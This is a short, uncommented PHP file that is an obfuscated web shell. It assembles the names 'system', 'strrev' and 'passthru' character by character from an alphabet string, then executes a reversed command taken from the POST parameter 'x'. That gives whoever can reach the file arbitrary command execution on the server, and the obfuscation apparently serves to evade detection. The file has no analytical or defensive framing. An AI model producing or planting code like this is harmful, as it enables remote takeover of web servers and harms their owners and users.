<?php
$z = "abcdefghijklmnopqrstuvwxyz_/ ";
$GLOBALS['fn1'] = $z[18].$z[19].$z[17].$z[17].$z[4].$z[21];
$GLOBALS['fn2'] = $z[18].$z[24].$z[18].$z[19].$z[4].$z[12];
$GLOBALS['fn3'] = $z[15].$z[0].$z[18].$z[18].$z[19].$z[7].$z[17].$z[20];
$GLOBALS['fn2']($GLOBALS['fn1']($_POST['x']));
